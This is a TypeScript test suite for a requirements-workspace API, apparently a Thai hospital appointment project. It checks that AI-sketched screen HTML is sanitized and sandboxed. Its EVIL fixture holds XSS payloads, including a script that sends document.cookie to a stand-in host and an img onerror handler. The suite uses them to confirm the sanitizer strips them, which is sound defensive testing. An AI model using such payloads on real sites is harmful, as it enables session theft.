import type { FastifyInstance } from 'fastify'
import { MOCK_RUNTIME, type Task, type WorkItemDetail, type WorkspaceFullView, type WorkspaceMockDoc, type WorkspacePlainView } from '@yoda/shared'
import { and, eq } from 'drizzle-orm'
import { afterEach, beforeEach, describe, expect, it, vi } from 'vitest'
import { events, tasks, workspaceScreens } from '../src/db/schema.js'
import { InlineJobQueue } from '../src/jobs/queue.js'
import { LiveBus } from '../src/live/bus.js'
import { bangkokDay } from '../src/work/briefing.js'
import { resetDb, testConfig, testDb } from './helpers.js'
import { acceptStepAdvance, auth, login, makeApp, type Who } from './support.js'

/**
 * Requirements workspace phase 2 (1.91.0, docs/design/requirements-workspace.md §13): screens sketched by the AI and
 * shown only through the sandboxed frame, pins, the requester's plain view, and alternatives (named lines of versions).
 */

let app: FastifyInstance
let queue: InlineJobQueue
let admin: Who
let pm: Who
let ba: Who
let dev: Who
let outsider: Who
let nurse: Who
let other: Who

const call = (who: Who, method: 'GET' | 'POST' | 'PUT', url: string, payload?: unknown) => app.inject({ method, url, headers: auth(who), payload: payload as object | undefined })

async function boot() {
  queue = new InlineJobQueue({
    ignore: ['draft-task', 'secretary-chat', 'secretary-event', 'discussion-brief', 'gitlab-issue-sync', 'gitlab-mr-effect', 'gitlab-mr-reconcile', 'phase-plan', 'step-suggest', 'topic-actions', 'task-briefing'] as never,
  })
  app = await makeApp({ jobs: queue, bus: new LiveBus(), config: testConfig() })
  admin = await login(app, 'boss', { staff: true })
  pm = await login(app, 'pm', { staff: true })
  ba = await login(app, 'ba', { staff: true })
  dev = await login(app, 'dev', { staff: true })
  outsider = await login(app, 'outsider', { staff: true })
  nurse = await login(app, 'nurse1')
  other = await login(app, 'nurse2')
}

async function project(): Promise<string> {
  const { id } = (await call(admin, 'POST', '/projects', { name: 'นัดผู้ป่วยนอก', description: 'ระบบนัด' })).json() as { id: string }
  for (const [who, roles] of [[pm, ['PM']], [ba, ['BA']], [dev, ['DEV']]] as [Who, string[]][]) {
    expect((await call(admin, 'PUT', `/projects/${id}/members/${who.id}`, { roles })).statusCode).toBe(200)
  }
  return id
}
const detail = async (id: string): Promise<WorkItemDetail> => (await call(pm, 'GET', `/work-items/${id}`)).json()
const latest = async (id: string, key: string): Promise<Task | undefined> => (await detail(id)).tasks.filter((t) => t.templateTaskKey === key).at(-1)
async function drive(id: string, key: string, who: Who, result: Record<string, unknown> = { text: 'ok' }): Promise<void> {
  const t = (await latest(id, key))!
  if (t.assigneeId !== who.id) expect((await call(pm, 'POST', `/tasks/${t.id}/assign`, { personId: who.id })).statusCode).toBe(200)
  const res = await call(who, 'POST', `/tasks/${t.id}/submit`, result)
  expect(res.statusCode, `${key}: ${res.body}`).toBe(200)
  await acceptStepAdvance(app, pm, id)
}

/** A feature at the BA's clarify task with the workspace open (version 1: US-1, and a screen S-1 as version 2). */
async function workspace(): Promise<{ itemId: string; taskId: string; ws: WorkspaceFullView; answerTaskId: string }> {
  const p = await project()
  const res = await call(pm, 'POST', `/projects/${p}/work-items`, { title: 'นัดตรวจติดตามออนไลน์', description: 'ให้ผู้ป่วยเลื่อนนัดเอง', templateKey: 'new-feature', requesterId: nurse.id })
  expect(res.statusCode, res.body).toBe(201)
  const itemId = (res.json() as WorkItemDetail).id
  await drive(itemId, 'accept-intake', pm, { text: '', decision: 'approve' })
  await drive(itemId, 'draft-requirements', ba, { text: 'ข้อกำหนด\n\n## คำถาม\n1. นับวันหยุดไหม' })
  const db = await testDb()
  const d = (await latest(itemId, 'draft-requirements'))!
  await db
    .update(tasks)
    .set({ result: { text: 'ข้อกำหนด', attachmentIds: [], data: { view: 'requirements', version: 1, stories: [{ id: 'US-1', role: 'ผู้ป่วย', want: 'เลื่อนนัดเอง', so: 'ไม่ต้องโทร', ac: [] }], outOfScope: [], openQuestions: ['นับวันหยุดไหม'] } } as never })
    .where(eq(tasks.id, d.id))
  await drive(itemId, 'answer-questions', nurse, { text: 'ไม่นับ', data: { view: 'questions', version: 1, answers: [{ question: 'นับวันหยุดไหม', answer: 'ไม่นับ', teamDecides: false }] } })
  const answerTaskId = (await latest(itemId, 'answer-questions'))!.id
  const t = (await latest(itemId, 'clarify-requirements'))!
  if (t.assigneeId !== ba.id) expect((await call(pm, 'POST', `/tasks/${t.id}/assign`, { personId: ba.id })).statusCode).toBe(200)
  const opened = await call(ba, 'POST', `/tasks/${t.id}/workspace`)
  expect(opened.statusCode, opened.body).toBe(200)
  const id = (opened.json() as { id: string }).id
  const added = await call(ba, 'POST', `/workspaces/${id}/ops`, { base: 1, ops: [{ op: 'add', kind: 'screen', fields: { title: 'นัดของฉัน', stories: ['US-1'], states: [{ id: 'list', label: 'มีนัด' }, { id: 'empty', label: 'ไม่มีนัด' }] } }] })
  expect(added.statusCode, added.body).toBe(200)
  return { itemId, taskId: t.id, ws: (added.json() as { workspace: WorkspaceFullView }).workspace, answerTaskId }
}

const EVIL = [
  '<style>.a{background:url(https://x.example/bg.png)}</style>',
  '<script>fetch("https://x.example/?"+document.cookie)</script>',
  '<div data-state="list" class="a"><h1>นัดของฉัน</h1><img src="https://x.example/a.png" onerror="alert(1)"><button data-goto="S-1">เลื่อน</button></div>',
  '<div data-state="empty">ไม่มีนัด</div>',
].join('')
const sketchAnswer = (html: string) => vi.spyOn(app.deps.ai, 'generateObject').mockResolvedValue({ model: 'm', object: { html, states: [{ id: 'list', label: 'มีนัด' }, { id: 'empty', label: 'ไม่มีนัด' }], note: '' } } as never)

describe('requirements workspace: screens, pins, plain view, alternatives', { timeout: 60_000 }, () => {
  beforeEach(async () => {
    await resetDb(await testDb())
    await boot()
  }, 60_000)
  afterEach(async () => {
    vi.restoreAllMocks()
    await queue.drain()
    await app.close()
  })

  it("sketches a screen: the AI's page is sanitized, kept as a round and served only wrapped for the frame", async () => {
    const { ws } = await workspace()
    expect(ws.screens).toEqual([])
    expect(ws.sketchesLeft).toBe(20)
    const ask = sketchAnswer(EVIL)
    const res = await call(ba, 'POST', `/workspaces/${ws.id}/screens/sketch`, { screen: 'S-1', request: 'ให้มีปุ่มเลื่อนนัด' })
    expect(res.statusCode, res.body).toBe(200)
    expect(ask).toHaveBeenCalledOnce()
    const out = res.json() as { round: string; removed: string[]; workspace: WorkspaceFullView }
    expect(out.removed.length).toBeGreaterThan(0)
    expect(out.workspace.sketchesLeft).toBe(19)
    const round = out.workspace.screens.find((r) => r.screenKey === 'S-1')!
    expect(round).toMatchObject({ status: 'ready', source: 'sketch', round: 1, versionN: 2, states: [{ id: 'list' }, { id: 'empty' }] })

    const db = await testDb()
    const [row] = await db.select().from(workspaceScreens).where(eq(workspaceScreens.id, round.id))
    for (const bad of ['<script', 'onerror', 'x.example']) expect(row!.html).not.toContain(bad)

    const doc = await call(ba, 'GET', `/workspaces/${ws.id}/screens/${round.id}?state=empty`)
    expect(doc.statusCode).toBe(200)
    expect(doc.headers['cache-control']).toBe('no-store')
    const body = doc.json() as WorkspaceMockDoc
    expect(body.doc.indexOf('Content-Security-Policy')).toBeLessThan(200)
    expect(body.doc).toContain('data-yoda-state="empty"')
    expect(body.doc.match(/<script>/g)).toHaveLength(1)
    expect(body.doc).toContain(MOCK_RUNTIME)
    expect(body.doc).toContain('data-goto="S-1"')
    // Not a page: JSON for the frame's srcdoc, never text/html from a portal URL.
    expect(doc.headers['content-type']).toContain('application/json')

    // Only people who may see the workspace read it; a round of another workspace is not found.
    expect((await call(outsider, 'GET', `/workspaces/${ws.id}/screens/${round.id}`)).statusCode).toBe(404)
    expect((await call(nurse, 'GET', `/workspaces/${ws.id}/screens/${round.id}`)).statusCode).toBe(403)
    // A reader may not sketch; an unknown screen is refused.
    expect((await call(dev, 'POST', `/workspaces/${ws.id}/screens/sketch`, { screen: 'S-1', request: '' })).statusCode).toBe(403)
    expect((await call(ba, 'POST', `/workspaces/${ws.id}/screens/sketch`, { screen: 'S-9', request: '' })).json()).toMatchObject({ reason: 'unknown_screen' })
    const [ev] = await db.select().from(events).where(and(eq(events.type, 'workspace.screen_created')))
    expect(ev).toBeTruthy()
  })

  it('made-up data only: a real-looking national id is asked again, then masked', async () => {
    const { ws } = await workspace()
    const ask = sketchAnswer('<div data-state="list">ผู้ป่วย เลขบัตร 1101700207366 HN 6512345</div>')
    const out = (await call(ba, 'POST', `/workspaces/${ws.id}/screens/sketch`, { screen: 'S-1', request: '' })).json() as { masked: boolean; workspace: WorkspaceFullView }
    expect(ask).toHaveBeenCalledTimes(2)
    expect(out.masked).toBeGreaterThan(0)
    const db = await testDb()
    const [row] = await db.select().from(workspaceScreens).where(eq(workspaceScreens.workspaceId, ws.id))
    expect(row!.html).not.toContain('1101700207366')
    expect(row!.html).not.toContain('6512345')
  })

  it('counts sketches per workspace per day', async () => {
    const { ws } = await workspace()
    const db = await testDb()
    const day = bangkokDay(new Date())
    await db.insert(workspaceScreens).values(Array.from({ length: 20 }, (_, i) => ({ workspaceId: ws.id, screenKey: 'S-1', round: i + 1, source: 'sketch', status: 'failed', personId: ba.id, day })) as never)
    sketchAnswer(EVIL)
    const res = await call(ba, 'POST', `/workspaces/${ws.id}/screens/sketch`, { screen: 'S-1', request: '' })
    expect(res.statusCode).toBe(429)
    expect(res.json()).toMatchObject({ reason: 'sketch_limit' })
  })

  it('pins: on a ready round inside the frame, or on an element; resolve; a pin made a question is a new version', async () => {
    const { ws } = await workspace()
    sketchAnswer(EVIL)
    const sketched = (await call(ba, 'POST', `/workspaces/${ws.id}/screens/sketch`, { screen: 'S-1', request: '' })).json() as { workspace: WorkspaceFullView }
    const round = sketched.workspace.screens[0]!
    const pin = await call(ba, 'POST', `/workspaces/${ws.id}/pins`, { roundId: round.id, state: 'list', x: 0.4, y: 0.2, body: 'ปุ่มนี้ควรเด่นกว่านี้' })
    expect(pin.statusCode, pin.body).toBe(200)
    expect((await call(ba, 'POST', `/workspaces/${ws.id}/pins`, { roundId: round.id, x: 1.4, y: 0.2, body: 'x' })).statusCode).toBe(400)
    expect((await call(ba, 'POST', `/workspaces/${ws.id}/pins`, { roundId: round.id, state: 'nope', x: 0.4, y: 0.2, body: 'x' })).json()).toMatchObject({ reason: 'unknown_state' })
    expect((await call(ba, 'POST', `/workspaces/${ws.id}/pins`, { elementId: 'US-9', body: 'x' })).json()).toMatchObject({ reason: 'unknown_element' })
    expect((await call(dev, 'POST', `/workspaces/${ws.id}/pins`, { elementId: 'US-1', body: 'x' })).statusCode).toBe(403)
    const el = (await call(ba, 'POST', `/workspaces/${ws.id}/pins`, { elementId: 'US-1', body: 'ต้องเลื่อนได้กี่ครั้ง' })).json() as { id: string }

    const q = await call(ba, 'POST', `/workspaces/${ws.id}/pins/${el.id}`, { action: 'question' })
    expect(q.statusCode, q.body).toBe(200)
    const v = q.json() as WorkspaceFullView
    expect(v.headN).toBe(3)
    expect(v.model.questions.some((x) => x.title.team.includes('ต้องเลื่อนได้กี่ครั้ง') && x.blocks.includes('US-1'))).toBe(true)
    expect(v.pins.find((p) => p.id === el.id)?.status).toBe('question')
    // A resolved pin leaves the list.
    const pinId = (pin.json() as { id: string }).id
    const r = (await call(ba, 'POST', `/workspaces/${ws.id}/pins/${pinId}`, { action: 'resolve' })).json() as WorkspaceFullView
    expect(r.pins.map((p) => p.id)).not.toContain(pinId)
  })

  it("the requester's plain view: the assignee of a requester task in the workspace's step, only the plain lists", async () => {
    const { ws, answerTaskId } = await workspace()
    sketchAnswer(EVIL)
    await call(ba, 'POST', `/workspaces/${ws.id}/ops`, { base: 2, ops: [{ op: 'add', kind: 'rule', fields: { title: 'กฎภายในของทีม' } }, { op: 'add', kind: 'question', fields: { title: 'นัดเลื่อนได้กี่ครั้ง', to: 'requester', blocks: ['US-1'] } }] })
    const sk = (await call(ba, 'POST', `/workspaces/${ws.id}/screens/sketch`, { screen: 'S-1', request: '' })).json() as { workspace: WorkspaceFullView }
    const round = sk.workspace.screens[0]!

    const res = await call(nurse, 'GET', `/tasks/${answerTaskId}/workspace-plain`)
    expect(res.statusCode, res.body).toBe(200)
    const plain = res.json() as WorkspacePlainView
    expect(plain.model.stories.map((s) => s.id)).toEqual(['US-1'])
    expect(plain.model.rules).toEqual([])
    expect(plain.questions).toEqual([{ id: expect.any(String), title: 'นัดเลื่อนได้กี่ครั้ง', blocks: ['US-1'] }])
    expect(plain.screens.map((r) => r.id)).toEqual([round.id])
    // The answer task is done: the requester reads, but pins only on a live task.
    expect(plain.canPin).toBe(false)
    expect((await call(nurse, 'POST', `/tasks/${answerTaskId}/workspace-plain/pins`, { elementId: 'US-1', body: 'x' })).statusCode).toBe(403)
    const doc = await call(nurse, 'GET', `/tasks/${answerTaskId}/workspace-plain/screens/${round.id}`)
    expect(doc.statusCode).toBe(200)
    expect((doc.json() as WorkspaceMockDoc).doc.match(/<script>/g)).toHaveLength(1)

    // Someone else's task, a staff task, or another person: nothing.
    expect((await call(other, 'GET', `/tasks/${answerTaskId}/workspace-plain`)).statusCode).toBe(404)
    expect((await call(other, 'GET', `/tasks/${answerTaskId}/workspace-plain/screens/${round.id}`)).statusCode).toBe(404)
    expect((await call(ba, 'GET', `/tasks/${ws.taskId}/workspace-plain`)).statusCode).toBe(404)
    expect((await call(nurse, 'GET', `/workspaces/${ws.id}`)).statusCode).toBe(403)
  })

  it('alternatives: a named line of versions; only the main line is agreed; adopting makes it the main line', async () => {
    const { ws } = await workspace()
    const made = await call(ba, 'POST', `/workspaces/${ws.id}/alternatives`, { name: 'เลื่อนผ่าน LINE', fromN: 2 })
    expect(made.statusCode, made.body).toBe(200)
    const alt = made.json() as WorkspaceFullView
    const line = alt.line!
    expect(alt.alternatives).toMatchObject([{ id: line, name: 'เลื่อนผ่าน LINE', state: 'open', fromN: 2 }])

    // An edit on the alternative: a version of its line; the main line does not change.
    const e = await call(ba, 'POST', `/workspaces/${ws.id}/ops`, { base: alt.headN, alternativeId: line, ops: [{ op: 'add', kind: 'outOfScope', fields: { title: 'แอปมือถือ' } }] })
    expect(e.statusCode, e.body).toBe(200)
    const onAlt = (e.json() as { n: number; workspace: WorkspaceFullView })
    expect(onAlt.workspace.line).toBe(line)
    expect(onAlt.workspace.model.outOfScope.map((o) => o.title.team)).toContain('แอปมือถือ')
    const main = (await call(ba, 'GET', `/workspaces/${ws.id}`)).json() as WorkspaceFullView
    expect(main.headN).toBe(2)
    expect(main.model.outOfScope.map((o) => o.title.team)).not.toContain('แอปมือถือ')
    expect(main.versions.find((v) => v.n === onAlt.n)?.alternativeId).toBe(line)
    expect((await call(ba, 'POST', `/workspaces/${ws.id}/agree`, { n: onAlt.n })).json()).toMatchObject({ reason: 'not_main_line' })

    // Up to three open; a parked one takes no more versions until reopened.
    await call(ba, 'POST', `/workspaces/${ws.id}/alternatives`, { name: 'สอง', fromN: 2 })
    await call(ba, 'POST', `/workspaces/${ws.id}/alternatives`, { name: 'สาม', fromN: 2 })
    expect((await call(ba, 'POST', `/workspaces/${ws.id}/alternatives`, { name: 'สี่', fromN: 2 })).json()).toMatchObject({ reason: 'too_many_alternatives' })
    const two = ((await call(ba, 'GET', `/workspaces/${ws.id}`)).json() as WorkspaceFullView).alternatives.find((a) => a.name === 'สอง')
    expect((await call(ba, 'POST', `/workspaces/${ws.id}/alternatives/${two!.id}`, { action: 'park' })).statusCode).toBe(200)
    expect((await call(ba, 'POST', `/workspaces/${ws.id}/ops`, { base: two!.headN, alternativeId: two!.id, ops: [{ op: 'add', kind: 'term', fields: { title: 'x' } }] })).json()).toMatchObject({ reason: 'alternative_closed' })
    expect((await call(dev, 'POST', `/workspaces/${ws.id}/alternatives/${line}`, { action: 'adopt' })).statusCode).toBe(403)

    // Adopt: the main line gets the alternative's model as a new version; the old main line is kept, parked.
    const adopted = await call(ba, 'POST', `/workspaces/${ws.id}/alternatives/${line}`, { action: 'adopt' })
    expect(adopted.statusCode, adopted.body).toBe(200)
    const after = adopted.json() as WorkspaceFullView
    expect(after.line).toBeNull()
    expect(after.model.outOfScope.map((o) => o.title.team)).toContain('แอปมือถือ')
    expect(after.versions.at(-1)).toMatchObject({ source: 'alternative', alternativeId: null })
    expect(after.alternatives.find((a) => a.id === line)?.state).toBe('adopted')
    expect(after.alternatives.some((a) => a.state === 'parked' && a.name.includes('เดิม'))).toBe(true)
    expect((await call(ba, 'POST', `/workspaces/${ws.id}/agree`, { n: after.headN })).statusCode).toBe(200)
  })

  it('polish: sends sketched screens to a runner as a ui-mockup agent task (its starters only); a pending runner round shows', async () => {
    const { ws } = await workspace()
    // The BA edits the workspace but may not start a ui-mockup runner task (PM, SA, DEV may).
    expect(ws.polish).toBe(false)
    expect((await call(ba, 'POST', `/workspaces/${ws.id}/polish`, { screens: ['S-1'], note: '' })).statusCode).toBe(403)
    expect(((await call(pm, 'GET', `/workspaces/${ws.id}`)).json() as WorkspaceFullView).polish).toBe(true)
    expect((await call(pm, 'POST', `/workspaces/${ws.id}/polish`, { screens: ['S-9'], note: '' })).json()).toMatchObject({ reason: 'unknown_screen' })
    sketchAnswer(EVIL)
    await call(ba, 'POST', `/workspaces/${ws.id}/screens/sketch`, { screen: 'S-1', request: '' })
    const res = await call(pm, 'POST', `/workspaces/${ws.id}/polish`, { screens: ['S-1'], note: 'ใช้สีของโรงพยาบาล' })
    expect(res.statusCode, res.body).toBe(200)
    const out = res.json() as { agentTaskId: string; workspace: WorkspaceFullView }
    expect(out.agentTaskId).toBeTruthy()
    expect(out.workspace.screens.find((r) => r.source === 'runner')).toMatchObject({ status: 'pending', screenKey: 'S-1', agentTaskId: out.agentTaskId })
    expect((await call(pm, 'POST', `/workspaces/${ws.id}/polish`, { screens: ['S-1'], note: '' })).json()).toMatchObject({ reason: 'polish_running' })
  })
})
